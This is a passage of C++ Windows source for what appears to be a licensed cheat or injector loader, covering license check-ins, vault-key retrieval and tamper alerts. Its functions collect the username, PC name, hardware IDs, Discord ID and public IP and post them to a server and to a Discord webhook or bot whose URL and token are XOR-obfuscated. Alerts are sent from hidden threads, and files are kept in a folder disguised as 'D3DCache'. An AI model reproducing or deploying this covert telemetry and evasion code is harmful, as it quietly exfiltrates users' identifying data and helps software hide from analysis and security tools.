    app(SLTN_STR("\",\"anchor\":\"")); esc(json, jp, sizeof(json), tel.anchor);
    if (tel.hw_fp[0]) { app(SLTN_STR("\",\"hw_fp\":\"")); esc(json, jp, sizeof(json), tel.hw_fp); }
    if (prev_short[0]) { app(SLTN_STR("\",\"prev_hwid\":\"")); esc(json, jp, sizeof(json), prev_short); }
    if (tel.disk_id[0]) { app(SLTN_STR("\",\"disk_id\":\"")); esc(json, jp, sizeof(json), tel.disk_id); }
    if (tel.dc_id[0]) { app(SLTN_STR("\",\"dc_id\":\"")); esc(json, jp, sizeof(json), tel.dc_id); }
    if (tel.dc_user[0]) { app(SLTN_STR("\",\"dc_user\":\"")); esc(json, jp, sizeof(json), tel.dc_user); }
    if (tel.spoof_flags) {
        char sp_buf[16]{};
        _snprintf_s(sp_buf, sizeof(sp_buf), _TRUNCATE, "%u", (unsigned)tel.spoof_flags);
        app(SLTN_STR("\",\"spoof\":")); app(sp_buf);
        if (tel.spoof_reason[0]) { app(SLTN_STR(",\"spoof_reason\":\"")); esc(json, jp, sizeof(json), tel.spoof_reason); }
        app(SLTN_STR("\",\"pub_ip\":\"")); esc(json, jp, sizeof(json), pub_ip);
    } else {
        app(SLTN_STR("\",\"pub_ip\":\"")); esc(json, jp, sizeof(json), pub_ip);
    }
    app(SLTN_STR("\",\"loader_ver\":\"")); esc(json, jp, sizeof(json), loader_ver);
    app(SLTN_STR("\",\"label\":\"")); esc(json, jp, sizeof(json), label ? label : "");
    app(SLTN_STR("\",\"key_tag\":\"")); esc(json, jp, sizeof(json), key_tag ? key_tag : "");
    app(SLTN_STR("\",\"status\":\"")); esc(json, jp, sizeof(json), status ? status : "");
    {
        const char* tr = sltn_last_tamper_reason();
        if (tr && tr[0] && _stricmp(tr, SLTN_STR("unknown")) != 0) {
            app(SLTN_STR("\",\"tamper_reason\":\"")); esc(json, jp, sizeof(json), tr);
        }
    }
    app(SLTN_STR("\",\"nonce\":\"")); esc(json, jp, sizeof(json), nonce_hex);
    {
        char ts_buf[32]{};
        _snprintf_s(ts_buf, sizeof(ts_buf), _TRUNCATE, "%lld", (long long)req_ts);
        app(SLTN_STR("\",\"ts\":")); app(ts_buf);
    }
    if (client_mac[0]) { app(SLTN_STR(",\"client_mac\":\"")); app(client_mac); app("\""); }
    app(SLTN_STR(",\"client_notified\":")); app(direct_notified ? SLTN_STR("true") : SLTN_STR("false"));
    app("}");
    json[jp] = 0;

    bool allow = true;
    bool got_reply = false;
    HINTERNET ses = WinHttpOpen(SLTN_WSTR(L"Mozilla/5.0"), WINHTTP_ACCESS_TYPE_NO_PROXY, NULL, NULL, 0);
    if (!ses) {
        ensure_loader_locks();
        EnterCriticalSection(&g_pf_cs);
        g_pf.server_online = false;
        LeaveCriticalSection(&g_pf_cs);
        return true;
    }
    WinHttpSetTimeouts(ses, 1500, 1500, 1500, 1500);
    const DWORD t0 = GetTickCount();
    HINTERNET con = WinHttpConnect(ses, host, uc.nPort, 0);
    if (con) {
        DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
        HINTERNET req = WinHttpOpenRequest(con, L"POST", req_path, NULL, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
        if (req) {
            if (WinHttpSendRequest(req, SLTN_WSTR(L"Content-Type: application/json\r\n"), (DWORD)-1, json, (DWORD)jp, (DWORD)jp, 0) &&
                WinHttpReceiveResponse(req, NULL)) {
                DWORD status_code = 0, sc_sz = sizeof(status_code);
                WinHttpQueryHeaders(req, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                    NULL, &status_code, &sc_sz, NULL);
                char resp[1024] = {};
                DWORD rtot = 0, avail = 0;
                if (status_code == 200) {
                    sync_http_server_date(req);
                    while (WinHttpQueryDataAvailable(req, &avail) && avail > 0 && rtot + 1 < sizeof(resp)) {
                        DWORD to_read = (avail < sizeof(resp) - 1 - rtot) ? avail : (DWORD)(sizeof(resp) - 1 - rtot);
                        DWORD got = 0;
                        if (!WinHttpReadData(req, resp + rtot, to_read, &got) || got == 0) break;
                        rtot += got;
                    }
                    resp[rtot] = 0;
                }
                const char* p_trim = resp;
                while (*p_trim == ' ' || *p_trim == '\t' || *p_trim == '\r' || *p_trim == '\n') ++p_trim;
                const bool valid_srv_json = (status_code == 200 && *p_trim == '{' &&
                                             strstr(resp, SLTN_STR("\"allow\":")) != NULL);
                if (valid_srv_json) {
                    got_reply = true;
                    const DWORD rtt = GetTickCount() - t0;
                char sig_hex[160]{};
                char echo_nonce[32]{};
                char motd_val[192]{};
                char srv_reason[128]{};
                char srv_tok[134]{};
                char srv_dc_id[32]{};
                char srv_dc_user[48]{};
                extract_json_str_field(resp, SLTN_STR("sig"), sig_hex, sizeof(sig_hex));
                extract_json_str_field(resp, SLTN_STR("nonce"), echo_nonce, sizeof(echo_nonce));
                extract_json_str_field(resp, SLTN_STR("motd"), motd_val, sizeof(motd_val));
                extract_json_str_field(resp, SLTN_STR("reason"), srv_reason, sizeof(srv_reason));
                extract_json_str_field(resp, SLTN_STR("sess_tok"), srv_tok, sizeof(srv_tok));
                extract_json_str_field(resp, SLTN_STR("dc_id"), srv_dc_id, sizeof(srv_dc_id));
                extract_json_str_field(resp, SLTN_STR("dc_user"), srv_dc_user, sizeof(srv_dc_user));
                const bool srv_allow = (strstr(resp, SLTN_STR("\"allow\":false")) == NULL);
                const bool srv_unban = (strstr(resp, SLTN_STR("\"unban_clear\":true")) != NULL);
                char sign_msg[512]{};
                _snprintf_s(sign_msg, sizeof(sign_msg), _TRUNCATE, SLTN_STR("checkin|%d|%d|%s|%s"),
                            srv_allow ? 1 : 0, srv_unban ? 1 : 0, nonce_hex, motd_val);
                const bool has_sig = (sig_hex[0] != 0);
                const bool sig_valid =
                    has_sig && _stricmp(echo_nonce, nonce_hex) == 0 &&
                    sltn_verify_ecdsa_hex(sign_msg, strlen(sign_msg), sig_hex);

                ensure_loader_locks();
                EnterCriticalSection(&g_pf_cs);
                g_pf.server_online = has_sig ? sig_valid : true;
                g_pf.server_ping_ms = rtt;
                if ((!has_sig || sig_valid) && motd_val[0]) {
                    _snprintf_s(g_pf.motd, sizeof(g_pf.motd), _TRUNCATE, "%s", motd_val);
                }
                if (!has_sig || sig_valid) {
                    if (srv_tok[0]) _snprintf_s(g_srv_sess_tok, sizeof(g_srv_sess_tok), _TRUNCATE, "%s", srv_tok);
                    if (srv_dc_id[0]) _snprintf_s(g_srv_dc_id, sizeof(g_srv_dc_id), _TRUNCATE, "%s", srv_dc_id);
                    if (srv_dc_user[0]) _snprintf_s(g_srv_dc_user, sizeof(g_srv_dc_user), _TRUNCATE, "%s", srv_dc_user);
                    if (key_tag && key_tag[0]) _snprintf_s(g_srv_key_tag, sizeof(g_srv_key_tag), _TRUNCATE, "%s", key_tag);
                }
                LeaveCriticalSection(&g_pf_cs);
                if (has_sig && !sig_valid) {
                    allow = false;
                    if (deny_reason && deny_cap) {
                        _snprintf_s(deny_reason, deny_cap, _TRUNCATE, "%s", SLTN_STR("Server verification failed"));
                    }
                } else {
                    if (sig_valid && srv_unban) {
                        sltn_clear_tamper_strikes();
                        InterlockedExchange(&g_server_unban_clear, 1);
                    }
                    if (!srv_allow) {
                        allow = false;
                        if (deny_reason && deny_cap) {
                            _snprintf_s(deny_reason, deny_cap, _TRUNCATE, "%s",
                                        srv_reason[0] ? srv_reason : SLTN_STR("Key or HWID revoked"));
                        }
                    }
                }
                }
            }
            WinHttpCloseHandle(req);
        }
        WinHttpCloseHandle(con);
    }
    WinHttpCloseHandle(ses);
    if (!got_reply) {
        ensure_loader_locks();
        EnterCriticalSection(&g_pf_cs);
        g_pf.server_online = false;
        LeaveCriticalSection(&g_pf_cs);
    }
    return allow;
}

static bool fetch_slot_from_server(const uint8_t vault_salt[16], const uint8_t lookup_mac[32],
                                   SltnKeySlot* out_slot) {
    if (!out_slot) return false;
    wchar_t url_w[512]{};
    load_server_url_w(url_w);

    URL_COMPONENTSW uc{};
    wchar_t host[256]{}, base_path[256]{};
    uc.dwStructSize = sizeof(uc);
    uc.lpszHostName = host;
    uc.dwHostNameLength = _countof(host);
    uc.lpszUrlPath = base_path;
    uc.dwUrlPathLength = _countof(base_path);
    if (!WinHttpCrackUrl(url_w, 0, 0, &uc) || !host[0] || is_static_git_host_w(host))
        return false;

    size_t blen = wcslen(base_path);
    while (blen > 0 && base_path[blen - 1] == L'/') base_path[--blen] = 0;
    wchar_t req_path[320]{};
    _snwprintf_s(req_path, _countof(req_path), _TRUNCATE, SLTN_WSTR(L"%s/api/slot"), base_path);

    static const char kHex[] = "0123456789ABCDEF";
    char salt_hex[33]{}, mac_hex[65]{}, nonce_hex[17]{};
    for (int i = 0; i < 16; ++i) {
        salt_hex[i * 2] = kHex[(vault_salt[i] >> 4) & 0xF];
        salt_hex[i * 2 + 1] = kHex[vault_salt[i] & 0xF];
    }
    for (int i = 0; i < 32; ++i) {
        mac_hex[i * 2] = kHex[(lookup_mac[i] >> 4) & 0xF];
        mac_hex[i * 2 + 1] = kHex[lookup_mac[i] & 0xF];
    }
    uint8_t nbytes[8]{};
    (void)sltn_random_bytes(nbytes, sizeof(nbytes));
    for (int i = 0; i < 8; ++i) {
        nonce_hex[i * 2] = kHex[(nbytes[i] >> 4) & 0xF];
        nonce_hex[i * 2 + 1] = kHex[nbytes[i] & 0xF];
    }

    char body[256]{};
    int bl = _snprintf_s(body, sizeof(body), _TRUNCATE,
                         SLTN_STR("{\"salt\":\"%s\",\"mac\":\"%s\",\"nonce\":\"%s\"}"),
                         salt_hex, mac_hex, nonce_hex);
    if (bl <= 0) return false;

    bool ok = false;
    HINTERNET ses = WinHttpOpen(SLTN_WSTR(L"Mozilla/5.0"), WINHTTP_ACCESS_TYPE_NO_PROXY, NULL, NULL, 0);
    if (!ses) return false;
    WinHttpSetTimeouts(ses, 1500, 1500, 2000, 2000);
    HINTERNET con = WinHttpConnect(ses, host, uc.nPort, 0);
    if (con) {
        DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
        HINTERNET req = WinHttpOpenRequest(con, SLTN_WSTR(L"POST"), req_path, NULL, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
        if (req) {
            if (WinHttpSendRequest(req, SLTN_WSTR(L"Content-Type: application/json\r\n"), (DWORD)-1, body, (DWORD)bl, (DWORD)bl, 0) &&
                WinHttpReceiveResponse(req, NULL)) {
                char resp[1536]{};
                DWORD rtot = 0, avail = 0;
                while (WinHttpQueryDataAvailable(req, &avail) && avail > 0 && rtot + 1 < sizeof(resp)) {
                    DWORD to_read = (avail < sizeof(resp) - 1 - rtot) ? avail : (DWORD)(sizeof(resp) - 1 - rtot);
                    DWORD got = 0;
                    if (!WinHttpReadData(req, resp + rtot, to_read, &got) || got == 0) break;
                    rtot += got;
                }
                resp[rtot] = 0;
                char slot_hex[512]{}, echo_nonce[32]{}, sig_hex[160]{};
                if (strstr(resp, SLTN_STR("\"found\":true")) &&
                    extract_json_str_field(resp, SLTN_STR("slot"), slot_hex, sizeof(slot_hex)) &&
                    extract_json_str_field(resp, SLTN_STR("nonce"), echo_nonce, sizeof(echo_nonce)) &&
                    extract_json_str_field(resp, SLTN_STR("sig"), sig_hex, sizeof(sig_hex)) &&
                    _stricmp(echo_nonce, nonce_hex) == 0) {
                    char msg[640]{};
                    _snprintf_s(msg, sizeof(msg), _TRUNCATE, SLTN_STR("slot|%s|%s"), slot_hex, nonce_hex);
                    if (sltn_verify_ecdsa_hex(msg, strlen(msg), sig_hex)) {
                        SltnKeySlot tmp{};
                        if (strlen(slot_hex) == sizeof(tmp) * 2 &&
                            hex_to_bytes_exact(slot_hex, reinterpret_cast<uint8_t*>(&tmp), sizeof(tmp))) {
                            *out_slot = tmp;
                            ok = true;
                        }
                    }
                }
            }
            WinHttpCloseHandle(req);
        }
        WinHttpCloseHandle(con);
    }
    WinHttpCloseHandle(ses);
    return ok;
}

static SltnStatus unlock_vault_with_server_fallback(const char* raw_key, SltnUnlockedPayload* out_payload,
                                                   char* err, size_t err_cap) {
    SltnStatus st = unlock_vault_prefer_disk(raw_key, out_payload, err, err_cap);
    if (st != SLTN_ERR_BAD_KEY) return st;

    std::vector<uint8_t> pak;
    bool loaded_pak = load_masked_resource(SLTN_RES_PAK, pak);
    wchar_t pak_path[MAX_PATH]{};
    if (!loaded_pak && has_sidecar_vault_file(pak_path)) {
        HANDLE f = CreateFileW(pak_path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (f != INVALID_HANDLE_VALUE) {
            LARGE_INTEGER sz{};
            if (GetFileSizeEx(f, &sz) && sz.QuadPart > 0 && sz.QuadPart <= 64LL * 1024LL * 1024LL) {
                pak.resize((size_t)sz.QuadPart);
                DWORD tot = 0;
                while (tot < pak.size()) {
                    DWORD got = 0;
                    if (!ReadFile(f, pak.data() + tot, (DWORD)(pak.size() - tot), &got, NULL) || got == 0) break;
                    tot += got;
                }
                loaded_pak = (tot == pak.size());
            }
            CloseHandle(f);
        }
    }
    if (!loaded_pak || pak.empty()) return st;

    uint8_t vault_salt[16]{}, lookup_mac[32]{};
    SltnKeySlot srv_slot{};
    if (sltn_compute_pak_lookup(pak.data(), pak.size(), raw_key, vault_salt, lookup_mac) &&
        fetch_slot_from_server(vault_salt, lookup_mac, &srv_slot)) {
        st = sltn_unlock_vault_bytes_with_slot(pak.data(), pak.size(), &srv_slot, raw_key, out_payload, err, err_cap);
    }
    sltn_secure_wipe(lookup_mac, sizeof(lookup_mac));
    sltn_secure_wipe(&srv_slot, sizeof(srv_slot));
    sltn_secure_wipe(pak.data(), pak.size());
    return st;
}

static volatile LONG g_loader_discord_tier = 0;

static void json_esc_buf(char* dst, size_t cap, const char* src) {
    size_t j = 0;
    if (!dst || !cap) return;
    if (!src) { dst[0] = 0; return; }
    for (size_t i = 0; src[i] && j + 2 < cap; ++i) {
        const char c = src[i];
        if (c == '"' || c == '\\') {
            if (j + 3 >= cap) break;
            dst[j++] = '\\';
            dst[j++] = c;
        } else if ((unsigned char)c >= 0x20u) {
            dst[j++] = c;
        }
    }
    dst[j] = 0;
}

static char g_cached_loader_ver[96] = {};
static volatile LONG g_loader_ver_ready = 0;
static char g_cached_pub_ip[64] = {};
static char g_cached_pub_geo[96] = {};
static volatile LONG g_pub_ip_done = 0;

static void get_loader_version_str(char out[96], size_t cap) {
    if (!out || !cap) return;
    out[0] = 0;
    if (InterlockedCompareExchange(&g_loader_ver_ready, 0, 0) == 0) {
        wchar_t self_w[MAX_PATH]{};
        GetModuleFileNameW(NULL, self_w, _countof(self_w));
        const wchar_t* base = wcsrchr(self_w, L'\\');
        base = base ? (base + 1) : self_w;
        char base_a[48]{};
        WideCharToMultiByte(CP_UTF8, 0, base, -1, base_a, sizeof(base_a), NULL, NULL);
        char sha[65]{};
        uint64_t fsz = 0;
        sha256_file_hex(self_w, sha, &fsz);
        _snprintf_s(g_cached_loader_ver, sizeof(g_cached_loader_ver), _TRUNCATE,
                    "%.8s (%s) [%s]", sha[0] ? sha : "unknown", __DATE__, base_a[0] ? base_a : "loader");
        InterlockedExchange(&g_loader_ver_ready, 1);
    }
    _snprintf_s(out, cap, _TRUNCATE, "%s", g_cached_loader_ver);
}

static void fetch_public_ip_cached(char out_ip[64], char out_geo[96], bool allow_net_probe) {
    if (out_ip) out_ip[0] = 0;
    if (out_geo) out_geo[0] = 0;
    if (allow_net_probe && InterlockedCompareExchange(&g_pub_ip_done, 0, 0) == 0) {
        char ip[64] = {};
        HINTERNET ses = WinHttpOpen(SLTN_WSTR(L"Mozilla/5.0"), WINHTTP_ACCESS_TYPE_NO_PROXY, NULL, NULL, 0);
        if (ses) {
            WinHttpSetTimeouts(ses, 1200, 1200, 1500, 1500);
            HINTERNET con2 = WinHttpConnect(ses, SLTN_WSTR(L"api.ipify.org"), INTERNET_DEFAULT_HTTPS_PORT, 0);
            if (con2) {
                HINTERNET req2 = WinHttpOpenRequest(con2, SLTN_WSTR(L"GET"), SLTN_WSTR(L"/"), NULL, WINHTTP_NO_REFERER,
                                                    WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
                if (req2) {
                    if (WinHttpSendRequest(req2, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0) &&
                        WinHttpReceiveResponse(req2, NULL)) {
                        char resp[64]{};
                        DWORD got = 0;
                        if (WinHttpReadData(req2, resp, sizeof(resp) - 1, &got) && got > 0) {
                            resp[got] = 0;
                            size_t n = strlen(resp);
                            while (n > 0 && (resp[n - 1] == '\r' || resp[n - 1] == '\n' || resp[n - 1] == ' ')) resp[--n] = 0;
                            _snprintf_s(ip, sizeof(ip), _TRUNCATE, "%s", resp);
                        }
                    }
                    WinHttpCloseHandle(req2);
                }
                WinHttpCloseHandle(con2);
            }
            WinHttpCloseHandle(ses);
        }
        ensure_loader_locks();
        EnterCriticalSection(&g_pf_cs);
        if (ip[0] && !g_cached_pub_ip[0]) {
            _snprintf_s(g_cached_pub_ip, sizeof(g_cached_pub_ip), _TRUNCATE, "%s", ip);
            InterlockedExchange(&g_pub_ip_done, 1);
        }
        LeaveCriticalSection(&g_pf_cs);
    }
    ensure_loader_locks();
    EnterCriticalSection(&g_pf_cs);
    if (out_ip) _snprintf_s(out_ip, 64, _TRUNCATE, "%s", g_cached_pub_ip[0] ? g_cached_pub_ip : "-");
    if (out_geo) _snprintf_s(out_geo, 96, _TRUNCATE, "%s", g_cached_pub_geo[0] ? g_cached_pub_geo : "-");
    LeaveCriticalSection(&g_pf_cs);
}

static bool send_discord_raw_json(const char* json) {
    if (kSltnDiscordUrlLen == 0 || kSltnDiscordUrlLen >= 512 || !json || !json[0]) return false;

    char cfg[512]{};
    for (uint32_t i = 0; i < kSltnDiscordUrlLen; ++i) {
        cfg[i] = (char)(kSltnDiscordUrlMasked[i] ^
                        ((kSltnDiscordUrlMask >> ((i & 7u) * 8u)) & 0xFFu) ^
                        (uint8_t)(i * 0x5Du + 0x13u));
    }
    cfg[kSltnDiscordUrlLen] = 0;

    char url_a[512]{}, auth_a[320]{};
    if (_strnicmp(cfg, SLTN_STR("bot|"), 4) == 0) {
        char* p1 = cfg + 4;
        char* sep = strchr(p1, '|');
        if (!sep || !sep[1]) { sltn_secure_wipe(cfg, sizeof(cfg)); return false; }
        *sep = 0;
        _snprintf_s(url_a, sizeof(url_a), _TRUNCATE, SLTN_STR("https://discord.com/api/v10/channels/%s/messages"), p1);
        _snprintf_s(auth_a, sizeof(auth_a), _TRUNCATE, SLTN_STR("Authorization: Bot %s\r\nContent-Type: application/json\r\n"), sep + 1);
    } else if (_strnicmp(cfg, SLTN_STR("https://"), 8) == 0) {
        _snprintf_s(url_a, sizeof(url_a), _TRUNCATE, "%s", cfg);
        _snprintf_s(auth_a, sizeof(auth_a), _TRUNCATE, "%s", SLTN_STR("Content-Type: application/json\r\n"));
    } else {
        sltn_secure_wipe(cfg, sizeof(cfg));
        return false;
    }
    sltn_secure_wipe(cfg, sizeof(cfg));

    wchar_t url_w[512]{}, auth_w[320]{};
    MultiByteToWideChar(CP_UTF8, 0, url_a, -1, url_w, _countof(url_w));
    MultiByteToWideChar(CP_UTF8, 0, auth_a, -1, auth_w, _countof(auth_w));
    sltn_secure_wipe(url_a, sizeof(url_a));
    sltn_secure_wipe(auth_a, sizeof(auth_a));

    URL_COMPONENTSW uc{};
    wchar_t host[128]{}, path[384]{};
    uc.dwStructSize = sizeof(uc);
    uc.lpszHostName = host; uc.dwHostNameLength = _countof(host);
    uc.lpszUrlPath = path; uc.dwUrlPathLength = _countof(path);
    if (!WinHttpCrackUrl(url_w, 0, 0, &uc) || !host[0] || !path[0]) {
        sltn_secure_wipe(url_w, sizeof(url_w));
        sltn_secure_wipe(auth_w, sizeof(auth_w));
        return false;
    }

    bool sent_ok = false;
    HINTERNET ses = WinHttpOpen(SLTN_WSTR(L"Mozilla/5.0"), WINHTTP_ACCESS_TYPE_NO_PROXY, NULL, NULL, 0);
    if (ses) {
        WinHttpSetTimeouts(ses, 2000, 2000, 2000, 2500);
        HINTERNET con = WinHttpConnect(ses, host, uc.nPort, 0);
        if (con) {
            DWORD hflags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
            HINTERNET req = WinHttpOpenRequest(con, SLTN_WSTR(L"POST"), path, NULL, WINHTTP_NO_REFERER,
                                             WINHTTP_DEFAULT_ACCEPT_TYPES, hflags);
            if (req) {
                DWORD jlen = (DWORD)strlen(json);
                if (WinHttpSendRequest(req, auth_w, (DWORD)-1, (LPVOID)json, jlen, jlen, 0) &&
                    WinHttpReceiveResponse(req, NULL)) {
                    DWORD sc = 0, sc_sz = sizeof(sc);
                    WinHttpQueryHeaders(req, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                        NULL, &sc, &sc_sz, NULL);
                    sent_ok = (sc >= 200 && sc < 300);
                }
                WinHttpCloseHandle(req);
            }
            WinHttpCloseHandle(con);
        }
        WinHttpCloseHandle(ses);
    }
    sltn_secure_wipe(url_w, sizeof(url_w));
    sltn_secure_wipe(auth_w, sizeof(auth_w));
    return sent_ok;
}

struct DirectDiscordJob {
    char json[2048];
};

static DWORD WINAPI direct_discord_worker(LPVOID p) {
    sltn_hide_current_thread();
    DirectDiscordJob* job = (DirectDiscordJob*)p;
    if (job) {
        send_discord_raw_json(job->json);
        free(job);
    }
    return 0;
}

static bool send_discord_loader_embed(const char* title, int color, const char* status,
                                      const char* label, const char* key_tag, const char* reason,
                                      const char* upd_state, bool sync, bool allow_ip_probe) {
    if (kSltnDiscordUrlLen == 0 || kSltnDiscordUrlLen >= 512) return false;

    char user[64] = "?", pc[64] = "?", hwid[80] = "-", ip[64] = "-", geo[96] = "-", ver[96] = "-";
    DWORD ul = _countof(user), pl = _countof(pc);
    GetUserNameA(user, &ul);
    GetComputerNameA(pc, &pl);
    sltn_compute_hwid(NULL, hwid, sizeof(hwid));
    fetch_public_ip_cached(ip, geo, allow_ip_probe);
    get_loader_version_str(ver, sizeof(ver));

    char key_disp[64]{};
    _snprintf_s(key_disp, sizeof(key_disp), _TRUNCATE, "%s%s%s%s",
                (key_tag && key_tag[0]) ? key_tag : "-",
                (label && label[0]) ? " (" : "",
                (label && label[0]) ? label : "",
                (label && label[0]) ? ")" : "");

    char ver_disp[160]{};
    _snprintf_s(ver_disp, sizeof(ver_disp), _TRUNCATE, "%s%s%s",
                ver,
                (upd_state && upd_state[0]) ? " | " : "",
                (upd_state && upd_state[0]) ? upd_state : "");

    char ip_disp[168]{};
    _snprintf_s(ip_disp, sizeof(ip_disp), _TRUNCATE, "%s%s%s",
                ip,
                (geo[0] && geo[0] != '-') ? " (" : "",
                (geo[0] && geo[0] != '-') ? geo : "");
    if (geo[0] && geo[0] != '-') strcat_s(ip_disp, sizeof(ip_disp), ")");

    char t_e[96], s_e[128], u_e[64], p_e[64], i_e[180], k_e[96], v_e[180], r_e[128], dc_e[128], hw_disp[128];
    SltnDeviceTelemetry tel{};
    get_cached_device_telemetry(&tel);
    char dc_disp[128]{};
    if (tel.dc_id[0]) {
        _snprintf_s(dc_disp, sizeof(dc_disp), _TRUNCATE, "<@%s> (%s)", tel.dc_id, tel.dc_user[0] ? tel.dc_user : "-");
    } else if (tel.dc_user[0]) {
        _snprintf_s(dc_disp, sizeof(dc_disp), _TRUNCATE, "%s", tel.dc_user);
    } else {
        _snprintf_s(dc_disp, sizeof(dc_disp), _TRUNCATE, "-");
    }
    if (tel.prev_hwid[0]) {
        _snprintf_s(hw_disp, sizeof(hw_disp), _TRUNCATE, SLTN_STR("%.16s (prev: %.16s | anc: %.12s | fp: %.12s)"),
                    hwid[0] ? hwid : "-", tel.prev_hwid, tel.anchor, tel.hw_fp[0] ? tel.hw_fp : "-");
    } else {
        _snprintf_s(hw_disp, sizeof(hw_disp), _TRUNCATE, SLTN_STR("%.24s (anc: %.12s | fp: %.12s)"),
                    hwid[0] ? hwid : "-", tel.anchor, tel.hw_fp[0] ? tel.hw_fp : "-");
    }
    json_esc_buf(t_e, sizeof(t_e), title ? title : "Loader Event");
    json_esc_buf(s_e, sizeof(s_e), (status && status[0]) ? status : "-");
    json_esc_buf(u_e, sizeof(u_e), user);
    json_esc_buf(p_e, sizeof(p_e), pc);
    json_esc_buf(i_e, sizeof(i_e), ip_disp);
    json_esc_buf(k_e, sizeof(k_e), key_disp);
    json_esc_buf(v_e, sizeof(v_e), ver_disp);
    json_esc_buf(r_e, sizeof(r_e), (reason && reason[0]) ? reason : "-");
    json_esc_buf(dc_e, sizeof(dc_e), dc_disp);

    char json[2048]{};
    _snprintf_s(json, sizeof(json), _TRUNCATE,
        SLTN_STR("{\"username\":\"solutions Loader\",\"embeds\":[{\"title\":\"%s\","
                 "\"color\":%d,\"fields\":["
                 "{\"name\":\"Status\",\"value\":\"`%s`\",\"inline\":true},"
                 "{\"name\":\"User / PC\",\"value\":\"`%s@%s`\",\"inline\":true},"
                 "{\"name\":\"Discord\",\"value\":\"%s\",\"inline\":true},"
                 "{\"name\":\"Real IP\",\"value\":\"`%s`\",\"inline\":true},"
                 "{\"name\":\"Key / Plan\",\"value\":\"`%s`\",\"inline\":true},"
                 "{\"name\":\"Loader Version\",\"value\":\"`%s`\",\"inline\":true},"
                 "{\"name\":\"Detail\",\"value\":\"`%s`\",\"inline\":false},"
                 "{\"name\":\"HWID / Anchor\",\"value\":\"`%s`\",\"inline\":false}"
                 "]}]}"),
        t_e, color, s_e, u_e, p_e, dc_e, i_e, k_e, v_e, r_e, hw_disp);

    if (sync) return send_discord_raw_json(json);

    DirectDiscordJob* job = (DirectDiscordJob*)calloc(1, sizeof(DirectDiscordJob));
    if (!job) return false;
    _snprintf_s(job->json, sizeof(job->json), _TRUNCATE, "%s", json);
    HANDLE h = CreateThread(NULL, 0, direct_discord_worker, job, 0, NULL);
    if (h) { CloseHandle(h); return true; }
    free(job);
    return false;
}

static void post_discord_tamper_direct(int tier, const char* key_tag, const char* stage) {
    if (kSltnDiscordUrlLen == 0 || kSltnDiscordUrlLen >= 512) return;
    if (InterlockedCompareExchange(&g_loader_discord_tier, 0, 0) >= tier) return;

    char title[64]{};
    _snprintf_s(title, sizeof(title), _TRUNCATE, SLTN_STR("Tamper / RE Detected (Loader V%d)"), tier);
    const int color = (tier >= 3) ? 15158332 : ((tier == 2) ? 15105570 : 16753920);
    if (send_discord_loader_embed(title, color, stage ? stage : SLTN_STR("Loader"), "",
                                  (key_tag && key_tag[0]) ? key_tag : "none",
                                  sltn_last_tamper_reason(), SLTN_STR("Self-Destruct"), true, true)) {
        InterlockedExchange(&g_loader_discord_tier, tier);
    }
}

struct TamperAlertParam {
    int tier;
    char key_tag[32];
    char stage[48];
};

static DWORD WINAPI telemetry_tag_worker(LPVOID param) {
    sltn_hide_current_thread();
    TamperAlertParam* p = (TamperAlertParam*)param;
    if (p) {
        char tag[32]{};
        _snprintf_s(tag, sizeof(tag), _TRUNCATE, SLTN_STR("Tamper V%d"), p->tier);
        post_discord_tamper_direct(p->tier, p->key_tag, p->stage);
        telemetry_post_status("", p->key_tag, tag, NULL, 0);
        free(p);
    }
    return 0;
}

static void post_tamper_telemetry_async(int tier, const char* key_tag = "", const char* stage = NULL) {
    if (!stage) stage = "Loader";
    TamperAlertParam* p = (TamperAlertParam*)calloc(1, sizeof(TamperAlertParam));
    if (!p) return;
    p->tier = tier;
    if (key_tag) _snprintf_s(p->key_tag, sizeof(p->key_tag), _TRUNCATE, "%s", key_tag);
    if (stage) _snprintf_s(p->stage, sizeof(p->stage), _TRUNCATE, "%s", stage);
    HANDLE h = CreateThread(NULL, 0, telemetry_tag_worker, p, 0, NULL);
    if (h) CloseHandle(h);
    else free(p);
}

static void loader_cache_dir(wchar_t* out, size_t cap) {
    out[0] = 0;
    DWORD n = GetEnvironmentVariableW(SLTN_WSTR(L"LOCALAPPDATA"), out, (DWORD)cap);
    if (n > 0 && n + 32 < cap) {
        wcscat_s(out, cap, SLTN_WSTR(L"\\D3DCache"));
        CreateDirectoryW(out, NULL);
    }
}

static void save_loader_options(void) {
    wchar_t path[MAX_PATH]{};
    loader_cache_dir(path, _countof(path));
    if (!path[0]) return;
    wcscat_s(path, _countof(path), L"\\loader_cfg.bin");
    HANDLE f = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f != INVALID_HANDLE_VALUE) {
        DWORD w = 0;
        WriteFile(f, &g_opts, sizeof(g_opts), &w, NULL);
        CloseHandle(f);
    }
}

static void load_loader_options(void) {
    wchar_t path[MAX_PATH]{};
    loader_cache_dir(path, _countof(path));
    if (!path[0]) return;
    wcscat_s(path, _countof(path), L"\\loader_cfg.bin");
    HANDLE f = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f != INVALID_HANDLE_VALUE) {
        LoaderOptions tmp{};
        DWORD got = 0;
        if (ReadFile(f, &tmp, sizeof(tmp), &got, NULL) && got == sizeof(tmp) && tmp.magic == 0x534C544Fu) {
            if (tmp.attach_delay_ms < 500) tmp.attach_delay_ms = 500;
            if (tmp.attach_delay_ms > 5000) tmp.attach_delay_ms = 5000;
            g_opts = tmp;
        }
        CloseHandle(f);
    }
}

static void dpapi_save_key(const char* raw_key) {
    wchar_t path[MAX_PATH]{};
    loader_cache_dir(path, _countof(path));
    if (!path[0]) return;
